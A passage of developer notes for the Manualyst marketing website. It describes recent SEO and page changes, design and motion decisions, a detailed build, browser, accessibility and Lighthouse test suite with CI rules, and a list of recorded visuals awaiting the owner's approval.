outside fact read that day on the maker's own page and logged in `content/sources/<page>.md`:

- **Page assets** (P1-5): `scripts/fingerprint-assets.mjs`, an Astro integration, serves `public/analytics.js`,
  `public/share/download.js` (bundled with the modules it imports) and `public/share/download.css` minified under
  hashed names in `/_astro/` (`site-analytics.<hash>.js` and so on), cached for a year; the sources and their old
  addresses stay for the tests and for pages cached before the change (`test/static/fingerprint.test.mjs`).
- **No layout shift on `/download/mac`** (P1-4, CLS p75 0.22): the shift came with the sign-in step, which is gone;
  the open page has its links in the markup, and its script runs before the first paint (`blocking="render"`). On an
  Intel Mac Chrome may name the chip only after that paint, and the two links change places then: both have a box of
  one size, so what the boxes say changes and nothing moves. `test/browser/layout-shift.test.mjs` holds the page still
  on Macs of both chips (the Intel one named 30 ms late), a phone and an iPad, with the script or the service late.
- **The home page** (P1-2): "Manualyst: chat with your PDFs and manuals on Mac"; the category sentence names PDFs;
  the footer links home as "chat with your PDFs and manuals".
- **Bylines and author notes** (P1-1): `src/components/Byline.astro` and `AuthorNote.astro` on the comparison,
  comparison posts and every question page; the founder is their JSON-LD author. Docs pages keep the
  Organization as author: the site does not say who wrote them.
- **No SoftwareApplication** (P1-6): Google's software rich result needs a rating or review the app does not have,
  and none is made up. The facts it held are in the pages, `/llms.txt` and `/pricing.md`.
- **Question pages** (P2-5 to P2-8, P3): `src/layouts/Guide.astro`, listed in `src/lib/guides.ts` (the footer's
  Learn column and `/llms.txt` read it); `test/static/guides.test.mjs` holds each to its ledger, byline, Article and
  Questions. `/docs/limits` answers what the app does and where it stops (P2-9). Tag pages are all `noindex` (P2-1);
  release posts link the pages that own their features (`src/lib/release-topics.ts`, P3-6); the raw explainer files
  are sent with `X-Robots-Tag: noindex`.
- **Not done, and why:** `/guides/best-ai-for-reading-pdfs` (Google: 10 searches a month; the home page's FAQ
  answers it), a study-guide page (the app has no study-guide button to show), a documentation-tooling page (P3-5:
  an authoring-tool search, an owner's positioning call), Spanish and Portuguese pages (P3-7: real translations
  only), and the long paragraphs of `/docs/install-mac`, which is the app's own doc synced: split them in the app's
  `docs/install-macos.md`, then `npm run sync:docs`.

## Links, search titles and changed facts (25 December 2026)

A second pass, after an audit of the live site and of this branch's build:

- **Related pages** (`src/lib/related.ts`, `src/components/Related.astro`): every docs page, every question page and
  How it works end with three or four links chosen by hand. Before, eight question pages were linked from the footer
  only. A new page under `/docs`, `/claude`, `/compare`, `/guides`, `/explainers` or `/use-cases` needs a list there.
- **Search titles of the docs** (`src/lib/doc-meta.ts`): what a result shows, where the heading ("Patents", "Use in
  other apps") says too little outside the docs or the description was cut. The heading and the page's date stay.
- **Claude's limits changed**: Anthropic's upload article now gives classic projects 2,000 stored files and 10GB, where
  it said "Unlimited" on 14 December. `/claude/upload-limits` and the NotebookLM alternatives post say so, and the
  first has a table of the file types. Google's
  list of source types for its mobile app grew too (`/compare/notebooklm-source-limits`). Read the vendors' pages again
  before each change to these pages.
- **A new question page**, `/claude/videos-and-audio`: what Claude's models take in, and how a transcript fills the gap.
  Question pages have no row in `content/calendar.md`, whose test takes blog posts only; their record is their ledger.
- `test/static/related.test.mjs` holds the links, the lengths, and that no two pages share a title or description.

## Design decisions

- **Framework: Astro**, static output. Every page is plain HTML; a page's own small styles are inlined and the
  shared stylesheet is one cached file in `/_astro/` (`inlineStylesheets: "auto"` since 14 December 2026, when
  inlining the whole sheet into every page put 11 pages under Semrush's text-to-HTML ratio); JavaScript runs only for
  the theme toggle and phone menu, the reveal on scroll (inline in `Base.astro`), the looping clips
  (`src/scripts/clips.ts`), the made-up cited-answer tabs, the download page and, on the live site, the count
  of page visits (`public/analytics.js`). Markdown pages and the blog keep the text easy to check against the app's own files.
- **Direction: the page, checked.** The promise is "the page for every answer", so the site shows the real app
  doing exactly that: a citation tapped, its page opening, Check sources going value by value. The five owner
  leads (printed page, Check sources, exact model, drawings and languages, on your Mac) are the five numbered
  sections of the home page, each with a clip of the real app. Interactive pages (artifacts) are a second tier,
  framed by the checks around them, as the positioning note asks.
- **Held to the reference site (2026-11-30 redesign).** Another site of the owner's (its marketing source and
  the signed-in product, crawled read-only) set the bar; its patterns were reused, not its branding: an eyebrow over
  every section heading, fluid display type, sections in alternating tinted bands with fluid padding, a dark
  closing band, cards with one radius and three shadow steps, a sticky translucent header that stays on one
  line with a menu button below 64em, a CSS-only staggered reveal in the hero (420 ms, 80 ms steps), colour-only
  hover at 180 ms on one easing curve, a two-column FAQ, rule-only tables with captions, and CSS-drawn device
  frames (a Mac window and a phone) around real screens.
- **Palette:** cool paper and ink, not cream; one deep teal accent, related to the app's project colors;
  highlighter yellow only for cited text and "unknown". Tokens are in `src/styles/global.css`, primitives then
  semantic names, with a dark set used when the system is dark or the visitor picks dark (`data-theme` on the
  root). New in the redesign: `--band`, `--device`, `--shadow-sm`/`--shadow-lg`, `--ease`, `--dur`, `--display`.
  Contrast (WCAG): body text 15:1, soft text 7.7 to 9.8:1, accent text 5.4 to 9.6:1, button labels 6.4 (light)
  and 9.1 (dark), marked text 13.2 (light) and 6.7 (dark).
- **Type:** Literata (a serif designed for reading on screens, with Cyrillic, which the Ukrainian excerpt needs)
  for headings and quoted page text; Atkinson Hyperlegible Next for body and interface text. Self-hosted through
  Fontsource, the Latin files preloaded. Headings are fluid (`clamp`), from about 41px on a phone to 79px on a
  wide screen for the hero; body 18px (17px on small phones), lines under about 75 characters.
- **Real visuals, honestly labelled.** Phone clips are short muted loops (`PhoneClip`), light and dark, H.264 and
  VP9, `preload="none"` with a poster, played by `src/scripts/clips.ts` only while at least a third is on screen,
  paused in a hidden tab, never started on their own with reduced motion (the poster stays and the Play button
  works), always with a visible pause button. Stills (`Screen`) follow the theme with two lazy images; the hero's
  Mac still is one `<picture>` that follows the system theme and the toggle, loaded eagerly as the LCP image on
  wide screens (it is hidden on phones, where the headline is the LCP). Terminal recordings (`TermClip`) are VHS
  renders with macOS window chrome.
- **Motion (2026-11-30 polish), held to "motion that means something":** CSS and one small inline script, no
  library. A block marked `data-reveal` that starts wholly below the first screen fades and rises 18 px into place
  when it scrolls in (IntersectionObserver, 560 ms on the one easing curve, 90 ms steps between neighbours). The
  script starts after the load event and the fonts, so a late font never reflows the page under a rising block; a
  block already on screen is never hidden, so the hero and the LCP image are untouched. Only the script hides
  anything, so without JavaScript, with reduced motion (also when it is switched on mid-visit) and in print every
  block is simply there. Opacity and `transform` only, vertical only (nothing can scroll sideways or shift the
  layout); hover lifts use the separate `translate` property, only on cards that are links, with a mouse and with
  motion allowed. Two pieces carry meaning: the Check sources meters on the home page (three guides, 142 of 144,
  103 of 117 and 116 of 122 values found on their cited pages: the bar fills and the number counts up once; the
  real sentence is in the text and the animated number is `aria-hidden`) and the Docling pipeline on How it works
  (your PDF, `pdftotext`, Docling as optional, page ids and figures, describe and translate after import, search:
  each stage lights as it lands and draws its connector to the next; stacked on a phone, three across, then one
  row). Judged and left out: parallax device frames (a frame drifting around a playing clip is a third motion on
  one object), a drawn "tap a citation, the line lights up" hero sequence (the hero already plays the real clip,
  and a highlight drawn over a real capture would break "real visuals, honestly labelled"), a typing effect over
  the terminal clips (the VHS recordings already type, for real), 3D tilt on cards, an animated comparison table
  (the table reveals as one block), and GSAP (nothing here needs it).
- **Mark:** a page with a folded corner whose middle line is the accent color: the cited line. Drawn by hand as
  SVG (`src/components/Logo.astro`, `public/favicon.svg` with its own dark colors); no generated imagery.
  `scripts/make-images.sh` renders `public/og.png`, the touch icon and `favicon.ico`; `scripts/make-og.mjs`
  renders one Open Graph image per page and post into `public/og/`. `public/email/logo.png` is the same mark
  for emails (Gmail shows no SVG); `workers/api/README.md`, "Emails", has the two commands that render it.
- **SEO:** a title and description per page, a canonical URL, Open Graph and Twitter cards with a per-page image,
  JSON-LD on every page (Organization and WebSite; SoftwareApplication with the download, version and macOS
  requirement on the home page; FAQPage on the home and compare pages; BlogPosting on posts; BreadcrumbList on
  inner pages), `sitemap.xml` (approved posts and tags included, drafts never), `robots.txt`, `rss.xml` and
  `llms.txt`.
- **Layout:** phone first, one column until 48 to 52em. Controls that stand alone are at least 44 px (a short link on a
  small line, such as a breadcrumb, gets its 44 px from padding taken back by a negative margin), and every control
  outside running text has a target of at least 24 px (WCAG 2.5.8, `test/browser/a11y.test.mjs`); focus is a 3px
  outline, `main` takes focus from the skip link, a box that scrolls sideways (a table, a command block) can take
  focus, and nothing scrolls sideways (checked at 320, 360, 390, 402 and 1440 px). Code blocks use Shiki's
  github-dark with its comment colour lifted from 3.0:1 to 5.3:1 (`astro.config.mjs`).

## Testing

Everything below runs against a fresh **production build**: `astro build` and the content check with
`VERCEL_ENV=production`, `PUBLIC_DOWNLOADS=open` and no `SITE_DRAFTS`,
whatever the shell has set (`test/lib/build.mjs`). So `/download/mac` in `dist/` is the open page; a
build without the switch is made apart, in a throwaway copy, by the tests that look at one. Nothing in the
tests reaches the network,
except `npm run check:release`.

```bash
npm test                  # build, then the static checks (about 15 s)
npm run test:browser      # build, then Chrome at 320, 390 and 1440 px, light and dark (about 6 minutes on a Mac: the pages, motion and paper checks about 70 s, the private-link checks in three engines about a minute, the accessibility pass the rest)
npm run test:lighthouse   # build, then Lighthouse CI on desktop and mobile (about 3 min)
npm run test:all          # all three on one build
npm run check:release     # the live release check (network)
```

`--no-build` (`npm run test:browser -- --no-build`) reuses the `dist/` an earlier step built. The browser
checks and Lighthouse use the installed Google Chrome (`CHROME_PATH` to name another); GitHub's Ubuntu
runners have it. Each starts `astro preview` on a free port on 127.0.0.1 (with `--ignore-lock`, so it is a
foreground process stopped by its PID) and stops it at the end.

**`npm test`** (`test/static/`, node:test):

- the content check (`scripts/check-content.mjs`, its draft lock included);
- internal links and assets: every `href`, `src`, `data-src`, `srcset`, poster, Open Graph image and CSS
  `url()` that points inside the site resolves to a built file, every `#anchor` exists on its page, and the
  site URLs in the sitemap, RSS, `llms.txt` and `robots.txt` resolve; `www.` or `http:` links to the site fail;
- head metadata per page: exactly one title, description and canonical URL (the page's own, no trailing
  slash), `og:url` equal to it, and an Open Graph and Twitter image that exists, is a PNG and has the size the
  page states; no two indexable pages share a title or description;
- JSON-LD: one block per page, it parses, every node's `@type` has its required properties
  (`REQUIRED` in `test/lib/site.mjs`; a new type fails until it is added there), every site URL in it is
  canonical and built, `@id` references resolve, breadcrumbs end at the page itself;
- the sitemap lists exactly the indexable pages (not noindex, not a draft, not the 404 page);
- RSS parses, and each item links an indexable built post;
- the same checks on a second build in a throwaway copy with every post approved, so the posts, their
  BlogPosting data and RSS items are checked before the first one goes out;
- drafts (`test/static/drafts.test.mjs`): a planted draft post is left out of a production build even with
  `SITE_DRAFTS=1`; a preview build that shows it fails the content check when checked as production; a
  production build whose approved post links a draft fails; none of the site's own drafts is in the build;
- the order of posts (`test/static/post-order.test.mjs`): the rule on made-up posts, from every order they can
  arrive in (the later date first, releases of one day by version as numbers, other posts by slug), and in the
  build the blog index, the Releases tag page, RSS and `llms.txt` list the approved posts in that order;
- the content calendar (`test/static/calendar.test.mjs`): `content/calendar.md` parses, every status and kind is
  from the fixed lists, a published entry has its post with `draft: false` and its date, an entry being drafted
  or reviewed has its post with `draft: true` and is not in the production build, every post has an entry, and
  no gap after the newest published post is over 14 days; negatives on mutated copies;
- the blog skill (`test/static/blog-skill.test.mjs`): `.claude/skills/manualyst-blog/` loads (name, description,
  size), names every reference and script it ships, and, with the calendar and the facts ledgers, passes
  `scripts/check-content.mjs`'s rules; a planted em dash and a planted forbidden word fail; skipped where the
  local skill is absent (CI), and `test/static/aiseo.test.mjs` fails if any file of it is tracked;
- negatives (`test/static/negatives.test.mjs`): each check above fails on a mutated copy of `dist/` (a typo
  link, a missing anchor, image or srcset entry, a second canonical, broken or non-canonical JSON-LD, a
  sitemap missing a page or listing a noindex one, broken RSS);
- the release check (`test/static/release.test.mjs`) on a stand-in fetch: its probes and its pattern are the
  two contracts'; each check fails alone: a live page that is down, is not the open page, lacks a chip's link or
  names a GitHub release; a newest release that is not public or lacks a file; a download link that is not made or
  leads elsewhere; a link whose file is missing or empty; a file or the signed-in release answered, or refused with
  another code; an address that never answers; GitHub is never asked, no token is sent, no redirect of the service
  is followed, no file's bytes are read and no signed link is printed; and nothing of the old GitHub check (its
  code, `pick-dmg.js`, its fixture, `PUBLIC_RELEASE_REPO`) is left;
- the download page (`test/static/download.test.mjs`): the two shared fixtures' sha256; `dist/` has the open page, two
  plain links outside anything hidden or closed, with no form, no Turnstile and no other host's script; the places
  its script fills; the words under the links; a throwaway build without the switch offers no download and has
  nothing of the open page or of the old GitHub page; any other value of the switch, `signin` included, stops a
  production build and is the same as unset elsewhere, also with the old `PUBLIC_RELEASE_REPO` still set; the
  policy's hashes (exactly the layout's three, in both builds, and neither Turnstile's host nor GitHub's); and
  `public/share/download.js` in Node: it imports `api.js` alone, asks one address with no token, takes anything but
  a whole release for no answer, and tells a Mac from an iPad and one chip from the other;
- the site's text on updates and the download (`test/static/updates.test.mjs`): the sentences that say they need no
  account from 0.1.16, and that 0.1.11 to 0.1.15 update through one (home, install doc, Privacy, `llms.txt`, What's
  new's lede); What's new's 0.1.16 entry, and the phone page's words; what a copy at 0.1.10 or earlier
  must do, on each of the seven places that say it; that no page outside the blog says the app's updates or
  the download come from GitHub except for older copies; What's new's 0.1.11 entry against the release notes
  and 0.1.10's date; the Share link docs page (built, linked from the docs' navigation, the footer, the docs
  index and `llms.txt`, its facts) and the Recordings page's two new sections; the build's guard for the
  switch on throwaway copies (a production build on Vercel with another download page fails, no other build
  does); and `scripts/sync-docs.mjs` on made-up docs (it refuses one that still says GitHub);
- the support address and the header's account link (`test/static/support.test.mjs`): in the footer and the
  header of every page with the site's layout, the sentences on Privacy and `/signin`, and the content
  check's one exception with its negatives;
- page visits (`test/static/analytics.test.mjs`, #203): `public/analytics.js` in Node (only the live site's
  two hosts over https, never the viewer, Report, sign-in or the owner's page, never an address with a
  link's key, never with a placeholder token, the beacon added once as Cloudflare's documented tag (a
  deferred classic script with `data-cf-beacon`), nothing kept in the browser); in the
  build, exactly the pages of the layout carry the loader once and the listed five do not, and no other
  file names Cloudflare's analytics hosts; the viewer's and the forms' policies do not allow them and the
  download page's does; the build's guards on throwaway copies (a placeholder or malformed token, or a
  missing file, fails a production build on Vercel and no other; a download page with the loader and a
  policy lacking either host fails any build);
- the owner's page (`test/static/admin.test.mjs`): `public/share/admin.js` in Node (nobody signed in asks
  nothing; the service's 403 is the one sentence and keeps the session; a 401 ends it; only an answer of the
  service's shape is drawn; the address looked up goes in the request alone); `public/share/admin-accounts.js`
  (its three changes and the owner's error codes are the Worker's own, read from `workers/api`; what each
  outcome is called; a missing answer is never said to be a no); a page shown again on Back is emptied and
  starts over (on stand-ins for the page's elements); and the built page holds no
  number and no address, is `noindex`, in no sitemap, linked from no page, and loads its own script and
  Turnstile's only;
- Privacy against the Worker (`test/static/privacy.test.mjs`): the sentences about sign-ins, downloads and
  page visits, each fact read from `workers/api` (the tables' columns as every migration leaves them, 365 days,
  a link's ten minutes, the limit's keyed hash and its sweep, the clients, the one place each row is written, the
  deletes), and the download page's one read from the script that makes it;
- claims (`test/static/claims.test.mjs`): a paragraph, list item or cell that names a source-only feature (a
  tunnel, a guest link, the terminal client, `--no-web`) says "source", except on the docs pages about
  running from the source (whose first paragraph must say so) and What's new (whose lede must); Privacy and How it
  works name the Mac app's update check (Check for Updates, that it asks the service with no account from 0.1.16 and as
  the account before it, and GitHub only for older copies); outside the blog and What's new a guest link is named only
  to say that they are gone, and no sentence of a page, `llms.txt`, `llms-full.txt` or `pricing.md`, nor an answer in a page's structured data, says a download or
  an update needs an account but of a copy at 0.1.11 to 0.1.15; negatives on a mutated copy, the sentences the pages had
  among them;
- the version (`test/static/version.test.mjs`, rules in `test/lib/version.mjs`): every page shows `APP_VERSION`
  and no unsigned-app wording outside text about 0.1.0, the pages that name the version read the constant, and
  negatives on a mutated copy (a stale hero version, a stale JSON-LD version, "Open Anyway" on another page, an
  unreplaced `%APP_VERSION%`, a version newer than the release);
- private links (`test/static/share.test.mjs`): the shared fixture's sha256; in Node, the envelope code opens
  each of its vectors and gives each failing vector its state, a link without an id or a key makes no request,
  a share is read once, the error wording, the session's refresh rules and the Turnstile wrapper; on
  `vercel.json` and the build, the viewer's policy word for word, the other headers, that no path gets one
  header twice with different values, the rewrite, the frame's sandbox, no script from another host but
  Turnstile on the two forms, no inline script, robots and the sitemap; and the tests' stand-in for Vercel
  (`test/lib/vercel-serve.mjs`), which throws on a `source` it does not model.

**`npm run test:browser`** (`test/browser/`, Playwright's library with node:test):

- private links (`share.test.mjs`, `account.test.mjs`): served by `test/lib/vercel-serve.mjs`, because
  `astro preview` applies neither `vercel.json`'s headers nor its rewrites, with the service, the one CDN
  library and Turnstile's script answered inside the browser (`test/lib/share.mjs`), so the pages still call
  the real host. The viewer's checks run in Chrome, Firefox and WebKit; an engine whose Playwright build is
  missing is skipped by name on a developer's machine (`npx playwright install firefox webkit`) and fails the
  suite when `CI` is set, where the workflow installs both before the browser checks. Playwright's WebKit for
  Linux has no MediaRecorder, so there the canvas clip is checked only on a Mac. These pages load no web font,
  so their phone layout is checked in the system's font and in a wide one (`WIDE_FONT`), and a test clicks in
  the shared page only once the mouse reaches it (`sharedFrame`; Chromium sends earlier clicks to the viewer,
  #206). What they show is under Private links above. The Report form and sign-in run in Chrome;

- every built page at 320, 390 and 1440 px in light and dark: no sideways scroll (with the elements that stick
  out), no console error, exception, failed or 4xx/5xx request, and nothing loaded from another host but
  Turnstile's script, on the three pages with a sign-in or Report form (`/signin`, `/admin` and `/report`; the
  download page has neither, starts no download by itself, and is the one page that asks the service something,
  the newest release, which gets the contract's answer here);
- **device frames**: for every phone, Mac and terminal frame the page renders, every media file in it (both
  themes, each source, each poster) has the frame's screen aspect ratio within 1%, and the shown image or
  video fills the frame. `test/browser/frames.test.mjs` proves it catches the clipping bug of 2026-11-30 on a
  mutated copy of the home page: a 1200 x 640 clip in the hero phone, a phone frame 3% narrower than its
  clip (the clip still covers it, so only the aspect check sees it), and a video that does not fill its frame;
- **the download page** (`test/browser/download.test.mjs`, in Chromium, Firefox and WebKit): `dist/` itself, served
  with the headers, against a stand-in for the service, on a device each test names, whatever the machine is.
  Without JavaScript, or when the script cannot be loaded, both links are there and work, on a phone too. With it: one read
  with no token, the chip's link first by each way of telling, the service's version, date, sizes and checksums, and
  a click that asks for exactly that link's stable address; seven ways the read can fail, each leaving the section as
  it was built; a script that breaks on the browser it runs in, which leaves the links and still shows the release;
  an iPhone, an Android phone, an iPad and a Windows computer, with a share sheet, with a clipboard
  only, with neither, and with one that is cancelled or refused; no download by itself and no other host; and axe
  at 320, 390 and 1440 px, light and dark, on a Mac and a phone, with every part closed and open;
- **page visits** (`test/browser/analytics.test.mjs`, in Chrome): the browser is given the live site's
  address, answered from the build with `vercel.json`'s headers, with stand-ins for Cloudflare's two hosts.
  A page of the layout loads the beacon once with the token and its report gets out, also under the policy
  of `/download/mac`; the viewer with a key in its address, Report, sign-in, the owner's page
  and two addresses that are no page load nothing and report nothing; the service's pages refuse a beacon
  added by hand; a page opened with `#k=` is not counted; a visit after the viewer carries no referrer; on
  the tests' own host nothing is loaded. Negatives take each host out of the policy and must see the refusal;
- **the owner's page** (`test/browser/admin.test.mjs`, in Chrome, under its policy): signed out; the owner's
  stats and a lookup; anyone else (the 403 as one sentence, no data); signing out clears the page; a late
  answer is dropped; a session that is over; a limit with Try again; no JavaScript; the accounts list: its rows
  and buttons, a change by keyboard alone, a code that is too old and the new one, each outcome, signing out
  halfway, a page shown again after a sign-out elsewhere (the event is sent by hand: Playwright's Chrome runs
  without the back/forward cache); axe at 320, 390 and 1440 px, light and dark, in five states, with no sideways scroll in the
  system's font or a wide one;
- **the header's account link** (`test/browser/header.test.mjs`): "Sign in" signed out on four pages, with no
  request to the service for it, and "Account" in a tab with a session on the same four, with the same boxes, no
  layout shift, no request to the service for it (the download page's own read carries no token) and nothing of the session in the page; a value that is not a session reads "Sign in"; at 320 and 390 px it is a row of
  the phone menu. And the header's pages: the five on one row of the bar at 1024 and 1280 px, a row each in the phone
  menu at 320, 360, 390 and 768 px, and Compare marked as the current page on `/compare` and `/compare/chatpdf`; at
  568x320 and 667x331 the open menu scrolls to its last rows, and at 390x844 its boxes are the same as with no limit; a 44 px
  icon added to the bar at 1024 px must be caught;
- full-page screenshots of home, the comparison (`compare`), the index of comparisons (`compare-index`), how-it-works,
  showcase and download at each width and theme, in `test-results/screenshots/`. They are for looking at, not compared with a baseline: there is nothing to
  update when a page changes on purpose.

**Accessibility** (`test/browser/a11y.test.mjs`), in the same `npm run test:browser`: every built page at 390 and
1440 px, light and dark, with axe-core (an exact dev dependency; its default rules, best practices included) finding
nothing, every link, button and summary outside running text with a target of at least 24 by 24 px (padding and a
pseudo-element's hit area count, measured with `elementFromPoint`), and every `<summary>` showing a marker. Lighthouse
runs axe on four pages only; this found the docs' code comments at 3.0:1, two scrollable boxes no keyboard could
reach, the showcase cards' names hiding their text, the full-screen explainers without a heading, the breadcrumbs'
20 px targets and the download page's "Which Mac do I have?" with no sign that it opens (2026-11-30). Negatives inject
each defect into a real page.

**Motion** (`test/browser/motion.test.mjs`, helpers in `test/lib/motion.mjs`), in the same `npm run test:browser`:

- on `/`, `/how-it-works`, `/compare`, `/compare/notebooklm`, `/blog` and the newest post at 390 and 1440 px: layout-shift
  entries summed from the loaded page on, while it is scrolled in small steps and every reveal and count-up runs,
  are exactly 0 (measured after every font face has loaded: a late font swaps in and reflows the text whatever
  moves, about 0.035 on the home page at 390 px with the fonts held back 2.5 s, before the motion too, and that is
  the load's business, Lighthouse's CLS budget), nothing in the first screen is hidden at load, blocks below it really wait, and after the
  scroll every `data-reveal` block is at full opacity with no transform and every count-up shows its number;
- with reduced motion, and with JavaScript off, every block and count is final at load, without scrolling;
- a late font: with the fonts held back, the whole home page is scrolled at 390 px and no block may wait, rise or fade,
  then the fonts are let in and the reveal must work. A block rising when the font swapped in added its transform to
  the shift (0.125 against 0.035) until the reveal waited for the load event and the fonts. This used to compare the
  shift with and without motion, the fonts released on a timer, but the swap's own score depends on the frame it lands
  in (about 0.03 on a Mac, 0.4 to 0.7 on Linux with its wide DejaVu fallbacks) and two runs differed by 0.12 on CI with
  no motion involved (issue #1); a negative starts the reveal before the fonts and must be caught;
- the Check sources meters start counting only once they are on screen (at 390 and 1440 px);
- the Docling pipeline has its stages, stacked in order at 320 and 390 px and in one row at 1440 px;
- negatives on the real pages: a block hidden under reduced motion, a hidden block in the first screen, an
  unfinished count and a block pushed in at the top must each be caught;
- screenshots of the home hero at 390 and 1440 px and the newest post, in `test-results/screenshots/`.

**`npm run test:lighthouse`** (`scripts/lighthouse.mjs`, `@lhci/cli`): `/`, `/compare`, `/compare/notebooklm`,
`/how-it-works` and the newest post (`/blog/release-0-1-11`), three runs each, desktop and mobile; a page fails when its median run misses a budget.
Reports (HTML and JSON) and `summary.md` go to `test-results/lighthouse/`, never to a public server.

| Budget | Desktop | Mobile |
| --- | --- | --- |
| Performance | 99 or more | 95 or more |
| Accessibility, Best practices, SEO | 100 | 100 |
| Cumulative layout shift | 0 | 0 |

**`npm run check:release`** (`scripts/check-release.mjs`): the release as anyone gets it ("The download
page", above): https://manualyst.com/download/mac answers 200, hands out downloads without an account and names no
GitHub release address; the service tells the newest release, makes a download link for anyone and has the file
behind it, and refuses a file without a good signature and the signed-in newest release without a token.
Run it after every release; the files themselves are verified at release time by the Worker's release
script. `test/static/release.test.mjs` covers it on a stand-in fetch.

**CI** (GitHub Actions, private repository, so mind the minutes): `.github/workflows/ci.yml` runs `npm test`
(the build and the static checks) on every push, pull request and manual run (Run workflow), on ubuntu-latest
with Node 22. The browser checks and Lighthouse (about 24 of a full run's 25 minutes) run too, and the
screenshots and Lighthouse reports are uploaded as artifacts (14 days), unless the push changed content only:
`.github/ci-scope.mjs` decides, from the files the push changed. Content-only is `content/calendar.md`,
`content/sources/`, `.claude/` (the skills, the landscape skill's run log among them) and Markdown outside
`src/` and `public/`; anything else (`src/`, `public/`, `astro.config.mjs`, the package files, `scripts/`,
`test/`, the workflows, `vercel.json`) runs everything, and so do every pull request (this repository's
branches too, since a content-only push may have skipped them), a manual run, and a push whose changed files
cannot be worked out. On main the changed files are counted since the head of the last successful run on main
(GitHub's API with the run's token and `actions: read`), never the push's previous head, and runs on main are
never cancelled, so a cancelled or failed run's changes are not skipped by a content-only push after it; with
no successful run, or a failed lookup, everything runs. `test/static/ci.test.mjs` pins it. `.github/workflows/release-check.yml` runs the release check every Monday, by
hand (Run workflow) and on a push that changes it. Vercel still deploys from its CLI; CI never deploys.

**Changing a budget or a check on purpose.** The budgets are `BUDGETS` in `scripts/lighthouse.mjs`; lower one
only with the owner's OK, and say why in the commit. A check that fails on a real change is fixed in the site,
not in the test; when the rule itself changes (a new JSON-LD type, a new page kind), change the check in
`test/lib/site.mjs` or `test/lib/browser.mjs` and keep its negative in `negatives.test.mjs` or
`frames.test.mjs` failing for the defect it is for. A new frame kind belongs in `collectFrames`' selector.

## Lighthouse

CI runs Lighthouse on every push that is not content-only (the run's summary has the table; after the motion polish of 2026-11-30 every page
it measures, the newest post included, was 100 in all four categories on desktop and mobile, CLS 0). The table
below is the earlier hand run: local production build with drafts shown (`SITE_DRAFTS=1 npm run build`, served by
`astro preview`), Lighthouse 12.8, headless Chrome, 2026-11-30, after the redesign. Performance / Accessibility / Best practices / SEO:

| Page | Mobile | Desktop |
| --- | --- | --- |
| `/` | 99 / 100 / 100 / 100 (LCP 2.1 s) | 100 / 100 / 100 / 100 (LCP 0.5 s) |
| `/how-it-works` | 100 / 100 / 100 / 100 (LCP 1.9 s) | 100 / 100 / 100 / 100 (LCP 0.4 s) |
| `/showcase` | 99 / 100 / 100 / 100 (LCP 2.2 s) | 100 / 100 / 100 / 100 (LCP 0.4 s) |
| `/compare/notebooklm` | 100 / 100 / 100 / 100 (LCP 1.5 s) | 100 / 100 / 100 / 100 (LCP 0.3 s) |
| `/blog/check-sources` (as a draft) | 100 / 100 / 100 / 69 | 100 / 100 / 100 / 69 |
| `/blog/check-sources` (built as approved) | 100 / 100 / 100 / 100 (LCP 1.6 s) | 100 / 100 / 100 / 100 (LCP 0.3 s) |

CLS is 0 on every page. A draft post's SEO score is 69 only because drafts carry `noindex`; see the
approved-post row. Clips start only after the page's load event and an idle moment, and their posters
get their source then too, so neither competes with the first paint; with posters loading eagerly the
showcase was 95 on mobile.

## Held to the reference site

The owner named another of the owner's sites as the bar. On 2026-11-30 it was crawled read-only while signed in
(an own tab in the owner's browser over the DevTools protocol; only the phone menu toggle was clicked, no form,
setting or account action), and its marketing source and product source were read, read-only. The owner
allowed reusing its patterns; its name, palette
and text were not used. What was taken is listed under Design decisions ("Held to the reference site"). Where
the reference has a flaw, the site does better: the header never wraps a label to two lines, the current page
is marked with `aria-current`, Escape closes the phone menu, and the menu icon animates.

## Visuals and quotes needing the owner's approval

Nothing here may go to production before the owner approves it. Items 1 to 8 are new in the 2026-11-30
redesign; 9 onward were on the list before. The blog posts (item 5) are live with the owner's approval; the new post
in item 5 and the motion pieces (item 16) went live in the same round under the owner's go-ahead and are listed here
for review.

1. **Phone clips** (`public/media/clips/<name>-<light|dark>.mp4`, `.webm`, `-poster.webp`; 804 x 1748, from
   3x captures of an exact 402 x 874 viewport, 11 to 15 s, 0.6 to 1.2 MB each): recorded from the real web UI on
   an emulated phone, from a copy of the library cut down with the
   app's own CLI to the laptop project (Thunderobot, its 12-page Ukrainian manual) and the paper project (arXiv
   2611.15118), the app on its own port with the web off and automatic describe, translate and derive off. No
   chat message was sent; they show answers and pages saved earlier. "Show advanced options" was off, so no
   costs appear. `cite` (the paper answer, tap p. 8, the page opens), `cite-translated` (the laptop answer with
   the ports drawing, tap p. 2, English and the Ukrainian original), `search` (page search: an English word
   through the translation, "headset jack" through a figure description, the figure enlarged), `check-sources`
   (the laptop guide's report and its quotes), `artifact` (the laptop's Thunderbolt guide in the sandboxed
   viewer), `start` (start screen and the Library row). The laptop's brand and model appear (project name,
   photo, drawing). For the recordings, the data copy (only) was tidied: the two Thunderobot artifacts were
   renamed from `tb5-final-test.html` and `thunderobot-zero18-tb5.html` to `thunderbolt-5-check.html` and
   `zero-18-ports-guide.html` (also where the saved answers name them), the chat titled with the shop listing
   became "Does my laptop have a real Thunderbolt 5 port?", the manual's alias "ISO 15930" became "Zero 18 user
   manual" and the project subtitle "18-inch gaming laptop". Visible as recorded: the suggested questions in
   Ukrainian, the composer's wrapped placeholder, and Check sources reporting "3 hours" not found (the manual's
   text has a Cyrillic "З" for the 3).
2. **Phone stills** (`public/media/stills/*.webp`, 804 x 1748): the same sources, both themes; used in posts.
3. **Mac stills** (`public/media/stills/desk-*.webp`, 1600 x 1000): the web UI at 1280 x 800 in a drawn Mac
   window: the paper answer (the showcase and How it works), the translated page, the laptop answer with the ports drawing.
   The home page's example (`ReadingDesk.astro`) is no picture: it is text of the bee-code explainer and of its paper.
4. **Terminal recordings** (`public/media/term/*.mp4`, posters `.webp`): VHS with macOS window chrome, on a
   separate copy of the same cut-down library. `cli-tour` (`project list`, `search`), `cli-sources` (`outputs
   sources` on the laptop guide), `cli-ask` (a real `ask`, low effort, no web; the line with its estimated cost
   is hidden by a shell filter, nothing else changed), `agent-skill` (a real `claude -p` run with the manualyst
   skill, its streamed output rendered by a small formatter, not Claude Code's own screen; limited to Bash for
   manualyst, Read and Skill, effort low, no MCP servers, no hooks or memory). The copy's laptop project
   Instructions said the manual is in Russian; the copy only was changed to Ukrainian before the agent take
   (the real project likely has the same slip).
5. **Blog posts** (approved and published 2026-11-30): "Building on Docling", "Check sources", "Manualyst vs
